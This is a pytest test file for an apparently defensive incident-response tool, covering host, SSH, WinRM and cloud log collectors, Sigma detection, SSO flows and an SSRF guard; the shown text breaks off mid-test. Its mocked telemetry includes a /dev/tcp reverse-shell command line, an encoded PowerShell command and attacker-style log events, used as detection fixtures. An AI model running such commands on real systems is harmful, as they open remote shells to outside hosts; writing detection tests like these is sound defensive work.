import json
import os
import socket
import stat
import time
from types import SimpleNamespace
from unittest.mock import MagicMock, patch

from fastapi.testclient import TestClient

from src.api import app
from src.collectors.cloud_collector import (
    collect_aws_cloudtrail,
    collect_azure_activity_logs,
    collect_gcp_audit_logs,
    collect_oci_audit_logs,
)
from src.collectors.host_scraper import collect_live_host_telemetry, collect_network_sockets, collect_processes
from src.collectors.live_ingest import (
    SyslogUDPReceiver,
    clear_live_buffer,
    get_live_buffer,
    ingest_webhook_events,
)
from src.collectors.ssh_collector import collect_remote_ssh_telemetry, parse_ss_output
from src.collectors.watch_folder import scan_watch_folder


def test_host_scraper_processes_and_sockets_mocked():
    ps_output = (
        "PID USER COMMAND\n"
        "100 root /usr/sbin/sshd -D\n"
        "999 bob powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=\n"
    )
    lsof_output = (
        "COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE NAME\n"
        "sshd 100 root 3u IPv4 0x1 0t0 TCP 192.168.1.10:22->185.220.101.5:55122 (ESTABLISHED)\n"
        "python 200 uday 4u IPv4 0x2 0t0 TCP 127.0.0.1:8501 (LISTEN)\n"
    )

    def fake_run(cmd, timeout=8):
        if cmd[0] == "ps":
            return 0, ps_output, ""
        if cmd[0] == "lsof":
            return 0, lsof_output, ""
        return 1, "", ""

    with patch("src.collectors.host_scraper.platform.system", return_value="Linux"), \
         patch("src.collectors.host_scraper._run_cmd", side_effect=fake_run):
        procs, p_warn = collect_processes()
        socks, s_warn = collect_network_sockets()
        assert p_warn is None and s_warn is None
        assert len(procs) == 2
        assert procs[0].ioc_detected == "powershell"  # suspicious prioritized first
        assert any(s.ioc_detected == "185.220.101.5" for s in socks)


def test_live_host_telemetry_smoke():
    res = collect_live_host_telemetry(include_processes=True, include_sockets=True, include_logs=False)
    assert res["sources"]["processes"] > 0
    assert "artifacts" in res


def test_watch_folder_deduplication_and_detection(tmp_path):
    watch_dir = tmp_path / "drop"
    watch_dir.mkdir()
    state_file = str(tmp_path / "state.json")

    eml = watch_dir / "alert.eml"
    eml.write_text(
        "From: attacker@evil.com\nTo: sec@corp.local\nSubject: Reset\n\nClick https://evil-phish.example/auth\n"
    )

    scan1 = scan_watch_folder(str(watch_dir), state_file=state_file, auto_investigate=False)
    assert len(scan1["new_files"]) == 1
    assert any(a.ioc_detected == "https://evil-phish.example/auth" for a in scan1["artifacts"])

    # Second scan with no new files should skip already-processed artifact
    scan2 = scan_watch_folder(str(watch_dir), state_file=state_file, auto_investigate=False)
    assert scan2["new_files"] == []


def test_webhook_ingest_and_syslog_udp_receiver():
    clear_live_buffer()
    out = ingest_webhook_events([
        {
            "host": "prod-api-01",
            "user": "deploy",
            "source": "auditd",
            "message": "sudo: deploy : COMMAND=/bin/bash -i",
            "src_ip": "198.51.100.77",
        }
    ])
    assert out["ingested_events"] == 1
    assert out["sigma_alerts"] >= 1
    assert len(get_live_buffer()) >= 2

    # Spin up UDP Syslog receiver on ephemeral localhost port
    receiver = SyslogUDPReceiver(host="127.0.0.1", port=0)
    port = receiver.start()
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.sendto(b"<38>Oct 12 15:00:00 web-01 sshd[44]: Failed password for root from 203.0.113.88 port 22", ("127.0.0.1", port))
        sock.close()
        time.sleep(0.25)
    finally:
        receiver.stop()

    buf = get_live_buffer(limit=20)
    assert any("203.0.113.88" in str(item.get("ioc_detected") or "") for item in buf)


def test_api_live_collector_endpoints(tmp_path):
    clear_live_buffer()
    client = TestClient(app)

    resp = client.post(
        "/api/v1/ingest/webhook",
        json={"host": "db-01", "user": "ops", "message": "AWS StopLogging invoked from 185.220.101.9"},
    )
    assert resp.status_code == 200
    data = resp.json()
    assert data["ingested_events"] == 1
    assert data["sigma_alerts"] >= 1

    feed = client.get("/api/v1/live/telemetry").json()
    assert feed["count"] >= 2

    drop = tmp_path / "api_drop"
    drop.mkdir()
    (drop / "auth.log").write_text("Oct 12 10:00:00 h1 sudo: u1 : USER=root ; COMMAND=/bin/bash -i\n")
    wresp = client.post(f"/api/v1/live/watch-scan?watch_dir={drop}")
    assert wresp.status_code == 200
    assert wresp.json()["sigma_hits"] >= 1

    sresp = client.post("/api/v1/live/scrape?include_logs=false")
    assert sresp.status_code == 200
    assert sresp.json()["artifacts_count"] > 0

    dresp = client.delete("/api/v1/live/telemetry")
    assert dresp.status_code == 200
    assert client.get("/api/v1/live/telemetry").json()["count"] == 0

    sys_resp = client.get("/api/v1/system/status")
    assert sys_resp.status_code == 200
    sys_data = sys_resp.json()
    assert len(sys_data["sigma_rules"]) >= 5
    assert sys_data["yara_total_rules"] >= 7

    stix_resp = client.post(
        "/api/v1/stix",
        json={"artifacts": sresp.json()["artifacts"][:2], "report": "Ad-hoc check"},
    )
    assert stix_resp.status_code == 200
    assert stix_resp.json()["type"] == "bundle"


def test_ssh_collector_mocked_and_api():
    ss_out = (
        "Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process\n"
        "tcp ESTAB 0 0 10.0.1.5:51234 198.51.100.44:4444 users:((\"bash\",pid=902,fd=3))\n"
        "tcp LISTEN 0 128 127.0.0.1:8000 0.0.0.0:* users:((\"uvicorn\",pid=101,fd=4))\n"
    )
    ss_arts = parse_ss_output(ss_out, "prod-web-02")
    assert len(ss_arts) == 2
    assert ss_arts[0].source_type == "HOST_NETSTAT"
    assert ss_arts[0].ioc_detected == "198.51.100.44"

    def _make_channel_result(out_text: str, rc: int = 0):
        stdout = MagicMock()
        stdout.read.return_value = out_text.encode("utf-8")
        stdout.channel.recv_exit_status.return_value = rc
        stderr = MagicMock()
        stderr.read.return_value = b""
        return None, stdout, stderr

    def fake_exec(cmd, timeout=12):
        if cmd.startswith("uname -s"):
            return _make_channel_result("Linux\nprod-web-02\n")
        if cmd.startswith("ps -eo"):
            return _make_channel_result(
                "PID USER COMMAND\n"
                "101 root /usr/sbin/sshd -D\n"
                "902 www-data bash -i >& /dev/tcp/198.51.100.44/4444 0>&1\n"
            )
        if cmd.startswith("lsof -i"):
            return _make_channel_result(
                "COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE NAME\n"
                "bash 902 www-data 3u IPv4 0x1 0t0 TCP 10.0.1.5:51234->198.51.100.44:4444 (ESTABLISHED)\n"
            )
        if "/var/log/auth.log" in cmd:
            return _make_channel_result(
                "Oct 12 10:15:00 prod-web-02 sshd[441]: Failed password for root from 203.0.113.77 port 55221 ssh2\n"
                "Oct 12 10:16:00 prod-web-02 sudo: www-data : USER=root ; COMMAND=/bin/bash -i\n"
            )
        return _make_channel_result("", rc=1)

    mock_client = MagicMock()
    mock_client.exec_command.side_effect = fake_exec

    with patch("src.collectors.ssh_collector.paramiko.SSHClient", return_value=mock_client):
        res = collect_remote_ssh_telemetry(
            host="10.0.1.5",
            username="ubuntu",
            password="supersecret-ssh-password",
            include_processes=True,
            include_sockets=True,
            include_logs=True,
        )

    assert res["remote_os"] == "Linux"
    assert res["hostname"] == "prod-web-02"
    assert res["sources"]["processes"] == 2
    assert res["sources"]["network_sockets"] == 1
    assert res["sources"]["auth_security_logs"] == 2
    assert res["sources"]["sigma_matches"] >= 1
    iocs = {a.ioc_detected for a in res["artifacts"] if a.ioc_detected}
    assert "198.51.100.44" in iocs
    assert "203.0.113.77" in iocs
    mock_client.close.assert_called_once()

    client = TestClient(app)
    bad = client.post(
        "/api/v1/collect/ssh",
        json={"host": "bad host name!", "username": "ubuntu", "auto_investigate": False},
    )
    assert bad.status_code == 400

    with patch("src.api.collect_remote_ssh_telemetry", return_value=res):
        ok = client.post(
            "/api/v1/collect/ssh",
            json={
                "host": "10.0.1.5",
                "username": "ubuntu",
                "password": "supersecret-ssh-password",
                "auto_investigate": False,
            },
        )
    assert ok.status_code == 200
    body = ok.json()
    assert body["hostname"] == "prod-web-02"
    assert body["case_id"] is None
    assert body["artifacts_count"] == len(res["artifacts"])
    assert "supersecret-ssh-password" not in ok.text

    # Verify uploaded key is written with 0600 temp storage and scrubbed/deleted on both success and failure
    seen_key_paths: list[str] = []

    def fake_upload_collect(**kwargs):
        kp = kwargs.get("key_path")
        assert kp and os.path.isfile(kp)
        mode = stat.S_IMODE(os.stat(kp).st_mode)
        assert mode == 0o600
        seen_key_paths.append(kp)
        return res

    with patch("src.api.collect_remote_ssh_telemetry", side_effect=fake_upload_collect):
        up_ok = client.post(
            "/api/v1/collect/ssh/upload",
            files={"key_file": ("id_ed25519", b"-----BEGIN OPENSSH PRIVATE KEY-----\nTEMPSECRET\n", "application/octet-stream")},
            data={"host": "10.0.1.5", "username": "ubuntu", "key_passphrase": "key-pass-secret", "auto_investigate": "false"},
        )
    assert up_ok.status_code == 200
    assert up_ok.json()["hostname"] == "prod-web-02"
    assert len(seen_key_paths) == 1
    assert not os.path.exists(seen_key_paths[0])
    assert "TEMPSECRET" not in up_ok.text
    assert "key-pass-secret" not in up_ok.text

    def fake_upload_fail(**kwargs):
        seen_key_paths.append(kwargs["key_path"])
        raise RuntimeError("Simulated SSH connection failure")

    with patch("src.api.collect_remote_ssh_telemetry", side_effect=fake_upload_fail):
        up_err = client.post(
            "/api/v1/collect/ssh/upload",
            files={"key_file": ("id_rsa", b"-----BEGIN RSA PRIVATE KEY-----\nTEMPFAIL\n", "application/octet-stream")},
            data={"host": "10.0.1.5", "username": "ubuntu", "auto_investigate": "false"},
        )
    assert up_err.status_code == 502
    assert len(seen_key_paths) == 2
    assert not os.path.exists(seen_key_paths[1])


def test_cloud_collector_aws_and_azure_mocked_and_api():
    ct_events = {
        "Events": [
            {
                "CloudTrailEvent": json.dumps({
                    "eventTime": "2026-10-12T07:30:00Z",
                    "eventName": "CreateAccessKey",
                    "eventSource": "iam.amazonaws.com",
                    "sourceIPAddress": "198.51.100.99",
                    "userIdentity": {"userName": "dev-ops"},
                })
            },
            {
                "CloudTrailEvent": json.dumps({
                    "eventTime": "2026-10-12T07:32:00Z",
                    "eventName": "StopLogging",
                    "eventSource": "cloudtrail.amazonaws.com",
                    "sourceIPAddress": "203.0.113.55",
                    "userIdentity": {"userName": "attacker"},
                })
            },
        ]
    }
    captured_headers = {}

    def fake_aws_post(url, headers=None, data=None, timeout=15):
        captured_headers.update(headers or {})
        return SimpleNamespace(status_code=200, json=lambda: ct_events, text="")

    with patch("src.collectors.cloud_collector.requests.post", side_effect=fake_aws_post):
        aws_res = collect_aws_cloudtrail(
            access_key_id="AKIAIOSFODNN7EXAMPLE",
            secret_access_key="wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
            region="us-east-1",
        )

    assert aws_res["provider"] == "AWS CloudTrail"
    assert aws_res["raw_events_count"] == 2
    assert captured_headers.get("X-Amz-Target") == "CloudTrail_20131101.LookupEvents"
    assert "AWS4-HMAC-SHA256" in captured_headers.get("Authorization", "")
    assert any(a.source_type == "CLOUD_AWS_CLOUDTRAIL" for a in aws_res["artifacts"])
    assert any(a.ioc_detected == "203.0.113.55" for a in aws_res["artifacts"])

    def fake_azure_post(url, data=None, timeout=15):
        return SimpleNamespace(status_code=200, json=lambda: {"access_token": "az-tok-xyz"}, text="")

    def fake_azure_get(url, headers=None, params=None, timeout=15):
        assert headers["Authorization"] == "Bearer az-tok-xyz"
        return SimpleNamespace(
            status_code=200,
            json=lambda: {
                "value": [
                    {
                        "eventTimestamp": "2026-10-12T08:00:00Z",
                        "operationName": {"value": "Microsoft.Authorization/roleAssignments/write"},
                        "caller": "admin@corp.onmicrosoft.com",
                        "status": {"value": "Succeeded"},
                        "httpRequest": {"clientIpAddress": "185.220.101.9"},
                    }
                ]
            },
            text="",
        )

    with patch("src.collectors.cloud_collector.requests.post", side_effect=fake_azure_post), \
         patch("src.collectors.cloud_collector.requests.get", side_effect=fake_azure_get):
        az_res = collect_azure_activity_logs(
            subscription_id="11111111-2222-3333-4444-555555555555",
            tenant_id="aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee",
            client_id="ffffffff-1111-2222-3333-444444444444",
            client_secret="az-client-secret-value",
        )

    assert az_res["provider"] == "Azure Activity Logs"
    assert az_res["raw_events_count"] == 1
    assert any(a.source_type == "CLOUD_AZURE_ACTIVITY" for a in az_res["artifacts"])
    assert any(a.ioc_detected == "185.220.101.9" for a in az_res["artifacts"])

    client = TestClient(app)
    bad = client.post("/api/v1/collect/cloud", json={"provider": "unsupported_cloud", "auto_investigate": False})
    assert bad.status_code == 400

    with patch("src.api.collect_aws_cloudtrail", return_value=aws_res):
        ok_aws = client.post(
            "/api/v1/collect/cloud",
            json={
                "provider": "aws",
                "aws_access_key_id": "AKIAIOSFODNN7EXAMPLE",
                "aws_secret_access_key": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
                "auto_investigate": False,
            },
        )
    assert ok_aws.status_code == 200
    assert ok_aws.json()["provider"] == "AWS CloudTrail"
    assert "wJalrXUtnFEMI" not in ok_aws.text

    with patch("src.api.collect_azure_activity_logs", return_value=az_res):
        ok_az = client.post(
            "/api/v1/collect/cloud",
            json={
                "provider": "azure",
                "azure_subscription_id": "11111111-2222-3333-4444-555555555555",
                "azure_bearer_token": "az-tok-xyz",
                "auto_investigate": False,
            },
        )
    assert ok_az.status_code == 200
    assert ok_az.json()["provider"] == "Azure Activity Logs"
    assert "az-tok-xyz" not in ok_az.text


def test_gcp_oci_collectors_and_cloud_sso_flow_mocked():
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import rsa

    # 1. GCP collector + RSA Service Account JWT exchange
    rsa_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    pem_str = rsa_key.private_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PrivateFormat.PKCS8,
        encryption_algorithm=serialization.NoEncryption(),
    ).decode("utf-8")
    sa_json = json.dumps({
        "project_id": "sec-demo-proj",
        "client_email": "dfir@sec-demo-proj.iam.gserviceaccount.com",
        "private_key": pem_str,
    })

    def fake_gcp_post(url, headers=None, data=None, json=None, timeout=15):
        if "oauth2.googleapis.com/token" in url:
            return SimpleNamespace(status_code=200, json=lambda: {"access_token": "gcp-tok-999"}, text="")
        assert headers["Authorization"] == "Bearer gcp-tok-999"
        return SimpleNamespace(
            status_code=200,
            json=lambda: {
                "entries": [
                    {
                        "timestamp": "2026-10-12T10:00:00Z",
                        "protoPayload": {
                            "serviceName": "iam.googleapis.com",
                            "methodName": "CreateServiceAccountKey",
                            "authenticationInfo": {"principalEmail": "attacker@evil.org"},
                            "requestMetadata": {"callerIp": "198.51.100.77"},
                            "resourceName": "projects/sec-demo-proj/serviceAccounts/ops",
                        },
                    }
                ]
            },
            text="",
        )

    with patch("src.collectors.cloud_collector.requests.post", side_effect=fake_gcp_post):
        gcp_res = collect_gcp_audit_logs(service_account_json=sa_json)

    assert gcp_res["provider"] == "GCP Cloud Audit Logs"
    assert gcp_res["project_id"] == "sec-demo-proj"
    assert gcp_res["sigma_matches"] >= 1
    assert any(a.source_type == "CLOUD_GCP_AUDIT" and a.ioc_detected == "198.51.100.77" for a in gcp_res["artifacts"])

    # 2. OCI collector with Signature v1 + ST$ session token
    captured_oci_auth = {}

    def fake_oci_get(url, headers=None, timeout=15):
        captured_oci_auth.update(headers or {})
        return SimpleNamespace(
            status_code=200,
            headers={},
            json=lambda: [
                {
                    "eventTime": "2026-10-12T11:00:00Z",
                    "data": {
                        "eventName": "CreateApiKey",
                        "compartmentName": "root",
                        "resourceName": "backdoor-key",
                        "identity": {"principalName": "compromised-oci", "ipAddress": "203.0.113.88"},
                        "response": {"status": "200"},
                    },
                }
            ],
            text="",
        )

    with patch("src.collectors.cloud_collector.requests.get", side_effect=fake_oci_get):
        oci_res = collect_oci_audit_logs(
            region="us-ashburn-1",
            compartment_id="ocid1.tenancy.oc1..aaaa",
            private_key_pem=pem_str,
            session_token="UPST-SESSION-JWT",
        )

    assert oci_res["provider"] == "Oracle Cloud Audit Logs"
    assert 'keyId="ST$UPST-SESSION-JWT"' in captured_oci_auth["Authorization"]
    assert oci_res["sigma_matches"] >= 1
    assert any(a.source_type == "CLOUD_OCI_AUDIT" and a.ioc_detected == "203.0.113.88" for a in oci_res["artifacts"])

    # 3. Cloud SSO endpoints (status, Azure Device-Code start -> poll -> pull without static keys)
    client = TestClient(app)
    st_resp = client.get("/api/v1/collect/cloud/sso/status")
    assert st_resp.status_code == 200
    st_body = st_resp.json()
    for key in ("aws", "azure", "gcp", "oci"):
        assert key in st_body

    def fake_sso_http_post(url, data=None, json=None, timeout=15):
        if "devicecode" in url:
            return SimpleNamespace(
                status_code=200,
                json=lambda: {
                    "device_code": "dev-code-123",
                    "user_code": "ABCD-EFGH",
                    "verification_uri": "https://microsoft.com/devicelogin",
                    "expires_in": 900,
                    "interval": 5,
                },
                text="",
            )
        return SimpleNamespace(
            status_code=200,
            content=b'{"access_token":"sso-bearer-secret"}',
            json=lambda: {"access_token": "sso-bearer-secret"},
            text="",
        )

    def fake_sso_http_get(url, headers=None, params=None, timeout=15):
        if "/subscriptions" in url:
            return SimpleNamespace(
                status_code=200,
                json=lambda: {"value": [{"subscriptionId": "sub-sso-111", "displayName": "Corp Prod"}]},
                text="",
            )
        return SimpleNamespace(
            status_code=200,
            json=lambda: {
                "value": [
                    {
                        "eventTimestamp": "2026-10-12T12:00:00Z",
                        "operationName": {"value": "Microsoft.Authorization/roleAssignments/write"},
                        "caller": "sso-admin@corp.com",
                        "status": {"value": "Succeeded"},
                        "callerIpAddress": "185.220.101.44",
                    }
                ]
            },
            text="",
        )

    with patch("src.collectors.cloud_sso.requests.post", side_effect=fake_sso_http_post), \
         patch("src.collectors.cloud_sso.requests.get", side_effect=fake_sso_http_get), \
         patch("src.collectors.cloud_collector.requests.get", side_effect=fake_sso_http_get):
        start_r = client.post("/api/v1/collect/cloud/sso/start", json={"provider": "azure"})
        assert start_r.status_code == 200
        flow_id = start_r.json()["flow_id"]
        assert start_r.json()["user_code"] == "ABCD-EFGH"

        poll_r = client.post(f"/api/v1/collect/cloud/sso/poll/{flow_id}")
        assert poll_r.status_code == 200
        assert poll_r.json()["status"] == "authenticated"
        assert poll_r.json()["subscriptions"][0]["subscription_id"] == "sub-sso-111"

        pull_r = client.post(
            "/api/v1/collect/cloud",
            json={"provider": "azure", "use_sso": True, "sso_flow_id": flow_id, "auto_investigate": False},
        )
        assert pull_r.status_code == 200
        assert pull_r.json()["subscription_id"] == "sub-sso-111"
        assert pull_r.json()["raw_events_count"] == 1
        assert "sso-bearer-secret" not in pull_r.text

    with patch("src.api.collect_gcp_audit_logs", return_value=gcp_res), \
         patch("src.api.resolve_gcp_token_and_project", return_value=("gcp-tok-999", "sec-demo-proj")):
        gcp_api = client.post(
            "/api/v1/collect/cloud",
            json={"provider": "gcp", "use_sso": True, "auto_investigate": False},
        )
    assert gcp_api.status_code == 200
    assert gcp_api.json()["provider"] == "GCP Cloud Audit Logs"

    with patch("src.api.collect_oci_audit_logs", return_value=oci_res), \
         patch("src.api.resolve_oci_profile_config", return_value={
             "tenancy": "ocid1.tenancy.oc1..aaaa",
             "user": "",
             "fingerprint": "",
             "region": "us-ashburn-1",
             "private_key_pem": pem_str,
             "session_token": "UPST-SESSION-JWT",
         }):
        oci_api = client.post(
            "/api/v1/collect/cloud",
            json={"provider": "oci", "use_sso": True, "auto_investigate": False},
        )
    assert oci_api.status_code == 200
    assert oci_api.json()["provider"] == "Oracle Cloud Audit Logs"


def test_case_lifecycle_cleanup_and_delete(tmp_path):
    import sqlite3
    from src.db import case_manager

    test_db = str(tmp_path / "test_sentinel.db")
    with patch.object(case_manager, "DB_PATH", test_db):
        case_manager.init_db()
        cid = case_manager.create_case("llama3.1")
        assert case_manager.get_case(cid)["status"] == "IN_PROGRESS"

        updated = case_manager.cleanup_stale_cases()
        assert updated == 1
        assert case_manager.get_case(cid)["status"] == "INTERRUPTED"

        client = TestClient(app)
        del_r = client.delete(f"/api/v1/cases/{cid}")
        assert del_r.status_code == 200
        assert del_r.json()["status"] == "deleted"
        assert case_manager.get_case(cid) is None
        assert client.delete(f"/api/v1/cases/{cid}").status_code == 404
        conn = sqlite3.connect(test_db)
        assert conn.execute("SELECT COUNT(*) FROM cases").fetchone()[0] == 0
        conn.close()


def test_lifespan_syslog_status_and_case_copilot_mocked(tmp_path):
    from src.db import case_manager

    # Trigger lifespan cleanly on an ephemeral high port so system_status exercises SyslogUDPReceiver.is_alive()
    with patch.dict("os.environ", {"SENTINEL_SYSLOG_HOST": "127.0.0.1", "SENTINEL_SYSLOG_PORT": "0"}):
        with TestClient(app) as client:
            st = client.get("/api/v1/system/status")
            assert st.status_code == 200
            assert st.json()["syslog_receiver_active"] is True

    test_db = str(tmp_path / "copilot.db")
    fake_llm = MagicMock()
    fake_llm.invoke.return_value = SimpleNamespace(content="Host web-01 executed encoded PowerShell from 203.0.113.55 (T1059.001).")

    with patch.object(case_manager, "DB_PATH", test_db):
        case_manager.init_db()
        cid = case_manager.create_case("llama3.1")
        client = TestClient(app)
        with patch("src.agent.copilot.get_llm", return_value=fake_llm):
            ask_r = client.post(
                f"/api/v1/cases/{cid}/ask",
                json={"question": "Which host ran encoded PowerShell?"},
            )
            assert ask_r.status_code == 200
            assert "web-01" in ask_r.json()["answer"]

            snap_r = client.post(
                "/api/v1/cases/live-ssh-1/ask",
                json={
                    "question": "What happened?",
                    "snapshot_context": {"id": "live-ssh-1", "llm_model": "llama3.1", "artifacts": []},
                },
            )
            assert snap_r.status_code == 200
        assert client.post("/api/v1/cases/nonexistent-id/ask", json={"question": "hi"}).status_code == 404


def test_enterprise_parsers_and_scheduler_api(tmp_path):
    from src.db import case_manager
    from src.parsers.enterprise_parser import parse_enterprise_logs
    from src.parsers.sigma_scanner import scan_artifacts_with_sigma

    # 1. K8s + Zeek + Okta + M365 + GitHub logs
    ent_file = tmp_path / "enterprise.jsonl"
    ent_file.write_text(
        "\n".join([
            json.dumps({
                "kind": "Event",
                "verb": "create",
                "requestURI": "/api/v1/namespaces/prod/pods/web/exec",
                "requestReceivedTimestamp": "2026-10-12T10:00:00Z",
                "user": {"username": "ci-compromised"},
                "sourceIPs": ["198.51.100.25"],
                "objectRef": {"namespace": "prod", "resource": "pods", "subresource": "exec"},
                "responseStatus": {"code": 200},
            }),
            json.dumps({
                "ts": 1728720000.0,
                "uid": "C1",
                "id.orig_h": "10.0.0.9",
                "id.resp_h": "45.33.32.156",
                "id.resp_p": 4444,
                "proto": "tcp",
                "orig_bytes": 1200,
                "resp_bytes": 500,
            }),
            json.dumps({
                "published": "2026-10-12T10:02:00Z",
                "eventType": "user.mfa.factor.deactivate",
                "actor": {"alternateId": "admin@corp.com"},
                "client": {"ipAddress": "203.0.113.11"},
                "outcome": {"result": "SUCCESS"},
                "displayMessage": "User deactivated MFA factor",
            }),
            json.dumps({
                "CreationTime": "2026-10-12T10:03:00Z",
                "Workload": "Exchange",
                "Operation": "New-InboxRule",
                "UserId": "victim@corp.com",
                "ClientIP": "185.220.101.33",
                "ResultStatus": "Succeeded",
            }),
            json.dumps({
                "created_at": 1728720060000,
                "action": "repo.destroy",
                "actor": "rogue-dev",
                "org": "acme",
                "repo": "acme/secrets",
                "actor_ip": "198.51.100.77",
            }),
        ])
    )
    arts = parse_enterprise_logs(str(ent_file))
    types = {a.source_type for a in arts}
    assert types == {"K8S_AUDIT", "ZEEK_CONN", "IDP_OKTA", "IDP_M365", "IDP_GITHUB"}
    sigma_hits = scan_artifacts_with_sigma(arts)
    assert len(sigma_hits) >= 2

    # 2. Scheduler API CRUD + Run Now
    drop_dir = tmp_path / "sched_drop"
    drop_dir.mkdir()
    test_db = str(tmp_path / "sched.db")
    with patch.object(case_manager, "DB_PATH", test_db):
        case_manager.init_db()
        client = TestClient(app)
        cr = client.post(
            "/api/v1/schedules",
            json={
                "name": "Test Watch",
                "target_type": "watch_folder",
                "interval_minutes": 10,
                "watch_dir": str(drop_dir),
                "auto_investigate": False,
            },
        )
        assert cr.status_code == 200
        sid = cr.json()["id"]
        assert any(s["id"] == sid for s in client.get("/api/v1/schedules").json()["schedules"])
        run_r = client.post(f"/api/v1/schedules/{sid}/run")
        assert run_r.status_code == 200
        assert client.delete(f"/api/v1/schedules/{sid}").status_code == 200


def test_winrm_ssh_pinning_soar_auth_audit_and_worker(tmp_path):
    import base64
    from src import worker
    from src.collectors.ssh_collector import collect_remote_ssh_telemetry
    from src.collectors.winrm_collector import collect_remote_winrm_telemetry
    from src.db import case_manager

    # 1. SSH host-key fingerprint mismatch raises PermissionError -> API 403
    mock_key = MagicMock()
    mock_key.asbytes.return_value = b"ssh-ed25519-fake-host-key"
    mock_transport = MagicMock()
    mock_transport.get_remote_server_key.return_value = mock_key
    mock_client = MagicMock()
    mock_client.get_transport.return_value = mock_transport

    with patch("src.collectors.ssh_collector.paramiko.SSHClient", return_value=mock_client):
        try:
            collect_remote_ssh_telemetry(
                host="10.0.1.5",
                username="ubuntu",
                password="pw",
                expected_host_fingerprint="SHA256:WrongFingerprintValue",
            )
            assert False, "Expected PermissionError on fingerprint mismatch"
        except PermissionError:
            pass

    # 2. WinRM SOAP collector mocked
    def _b64(s: str) -> str:
        return base64.b64encode(s.encode("utf-8")).decode("ascii")

    winrm_responses = iter([
        "<s:Envelope xmlns:s='http://www.w3.org/2003/05/soap-envelope' xmlns:rsp='http://schemas.microsoft.com/wbem/wsman/1/windows/shell'><s:Body><rsp:Shell><rsp:ShellId>SH1</rsp:ShellId></rsp:Shell></s:Body></s:Envelope>",
        "<s:Envelope xmlns:s='http://www.w3.org/2003/05/soap-envelope' xmlns:rsp='http://schemas.microsoft.com/wbem/wsman/1/windows/shell'><s:Body><rsp:CommandResponse><rsp:CommandId>C1</rsp:CommandId></rsp:CommandResponse></s:Body></s:Envelope>",
        f"<s:Envelope xmlns:s='http://www.w3.org/2003/05/soap-envelope' xmlns:rsp='http://schemas.microsoft.com/wbem/wsman/1/windows/shell'><s:Body><rsp:ReceiveResponse><rsp:Stream Name='stdout'>{_b64('WIN-DC01')}</rsp:Stream></rsp:ReceiveResponse></s:Body></s:Envelope>",
        "<s:Envelope xmlns:s='http://www.w3.org/2003/05/soap-envelope' xmlns:rsp='http://schemas.microsoft.com/wbem/wsman/1/windows/shell'><s:Body><rsp:CommandResponse><rsp:CommandId>C2</rsp:CommandId></rsp:CommandResponse></s:Body></s:Envelope>",
        f"<s:Envelope xmlns:s='http://www.w3.org/2003/05/soap-envelope' xmlns:rsp='http://schemas.microsoft.com/wbem/wsman/1/windows/shell'><s:Body><rsp:ReceiveResponse><rsp:Stream Name='stdout'>{_b64(json.dumps([{'ProcessId': 444, 'Name': 'powershell.exe', 'CommandLine': 'powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA='}]))}</rsp:Stream></rsp:ReceiveResponse></s:Body></s:Envelope>",
        "<s:Envelope xmlns:s='http://www.w3.org/2003/05/soap-envelope' xmlns:rsp='http://schemas.microsoft.com/wbem/wsman/1/windows/shell'><s:Body><rsp:CommandResponse><rsp:CommandId>C3</rsp:CommandId></rsp:CommandResponse></s:Body></s:Envelope>",
        f"<s:Envelope xmlns:s='http://www.w3.org/2003/05/soap-envelope' xmlns:rsp='http://schemas.microsoft.com/wbem/wsman/1/windows/shell'><s:Body><rsp:ReceiveResponse><rsp:Stream Name='stdout'>{_b64('TCP 10.0.0.5:49152 198.51.100.22:4444 ESTABLISHED')}</rsp:Stream></rsp:ReceiveResponse></s:Body></s:Envelope>",
        "<s:Envelope xmlns:s='http://www.w3.org/2003/05/soap-envelope' xmlns:rsp='http://schemas.microsoft.com/wbem/wsman/1/windows/shell'><s:Body><rsp:CommandResponse><rsp:CommandId>C4</rsp:CommandId></rsp:CommandResponse></s:Body></s:Envelope>",
        f"<s:Envelope xmlns:s='http://www.w3.org/2003/05/soap-envelope' xmlns:rsp='http://schemas.microsoft.com/wbem/wsman/1/windows/shell'><s:Body><rsp:ReceiveResponse><rsp:Stream Name='stdout'>{_b64('Event[0]: Log Name: Security | Audit Failure | Event ID: 4625')}</rsp:Stream></rsp:ReceiveResponse></s:Body></s:Envelope>",
        "<s:Envelope xmlns:s='http://www.w3.org/2003/05/soap-envelope'/>",
    ])

    def fake_winrm_post(*args, **kwargs):
        return SimpleNamespace(status_code=200, text=next(winrm_responses))

    with patch("src.collectors.winrm_collector.requests.post", side_effect=fake_winrm_post):
        wres = collect_remote_winrm_telemetry(host="10.0.0.5", username="Administrator", password="pw")

    assert wres["hostname"] == "WIN-DC01"
    assert wres["sources"]["processes"] == 1
    assert wres["sources"]["network_sockets"] == 1
    assert wres["sources"]["auth_security_logs"] == 1
    assert wres["sources"]["sigma_matches"] >= 1

    # 3. SOAR Dispatch, Optional RBAC Middleware, Audit Log, & Worker Queue
    test_db = str(tmp_path / "sec_worker.db")
    tokens = json.dumps({"tok-view": {"user": "bob", "role": "viewer"}, "tok-adm": {"user": "alice", "role": "admin"}})
    with patch.object(case_manager, "DB_PATH", test_db), \
         patch.dict("os.environ", {"SENTINEL_AUTH_TOKENS": tokens}):
        case_manager.init_db()
        cid = case_manager.create_case("llama3.1")
        client = TestClient(app)

        assert client.get("/api/v1/cases").status_code == 401
        assert client.get("/api/v1/cases", headers={"X-API-Key": "tok-view"}).status_code == 200
        assert client.delete(f"/api/v1/cases/{cid}", headers={"X-API-Key": "tok-view"}).status_code == 403

        # SSRF guard blocks 127.0.0.1 without allow_internal=true
        ssrf = client.post(
            f"/api/v1/cases/{cid}/dispatch",
            headers={"X-API-Key": "tok-adm"},
            json={"action_type": "ticket_webhook", "target_url": "http://127.0.0.1:9999/hook", "dry_run": True, "confirmed": False},
        )
        assert ssrf.status_code == 400

        dry = client.post(
